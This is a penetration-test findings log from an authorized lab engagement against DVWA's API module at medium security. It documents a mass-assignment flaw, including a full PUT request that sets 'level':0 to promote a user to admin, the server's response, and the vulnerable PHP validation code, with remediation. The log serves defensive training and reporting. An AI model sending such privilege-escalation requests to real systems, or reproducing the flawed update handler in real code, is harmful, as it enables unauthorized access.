# Findings Log — DVWA API Security, Security: Medium

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Module: API Security
- Security level: medium
- Scope: owner-authorized lab engagement (owner's own environment)
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln-analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Earlier runtime blocker was observed before retest
- Phase: reconnaissance
- Status: confirmed
- Severity: info
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/api/v2/user/2
- Timestamp: 2026-08-18T11:13:10Z
- Description: Earlier in the day, API bootstrap errors temporarily prevented testing. The live retest below confirmed the route was operational again.
- Evidence:
  - Command: representative requests earlier in the day returned a bootstrap fatal error.
- Impact: Temporary test blocker only.
- Remediation: Keep API dependencies stable across the engagement.

## F-002 — Mass assignment lets the client self-promote to admin
- Phase: exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/api/v2/user/2
- Timestamp: 2026-08-18T12:53:14Z
- Description: The front-end only submits `{"name": ...}`, but the backend accepts an additional `level` property on the update route. Adding `"level":0` to the JSON body changed user 2 from a regular user to an admin in the API response.
- Evidence:
  - Command: PUT `/dvwa/vulnerabilities/api/v2/user/2?proof=api-medium-20260818b` with `{"name":"hacked","level":0}`
  - Output: response returned `{"id":2,"name":"hacked","level":0}`
  - Screenshot: ![DVWA API medium page](evidence/api-page-medium.png)
  - Request/Response:

HTTP Request
```http
PUT /dvwa/vulnerabilities/api/v2/user/2?proof=api-medium-20260818b HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/json
Content-Length: 27
Connection: keep-alive

{"name":"hacked","level":0}
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

{"id":2,"name":"hacked","level":0}
```
- Why this exchange proves the finding: the server accepted and applied a privileged field that the intended client flow does not submit.
- Impact: Attackers can elevate privileges or tamper with authorization attributes simply by adding undocumented JSON properties.
- Remediation: Use an allowlist DTO/schema for updates and ignore or reject privileged fields like `level` on user-controlled update operations.
- Vulnerable code:

```javascript
const data = JSON.stringify({name: name});
```
```php
private function validateUpdate($input)
{
    if (! isset($input['name'])) {
        return false;
    }
    return true;
}
...
if (array_key_exists ("level", $input)) {
    $this->data[$id]->level = intval ($input['level']);
}
```
- Why it is vulnerable: validation only requires `name`, but the update handler also honors attacker-supplied `level`, creating a classic mass-assignment flaw.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\api\source\medium.php`; `D:\xampp\htdocs\dvwa\vulnerabilities\api\src\UserController.php`
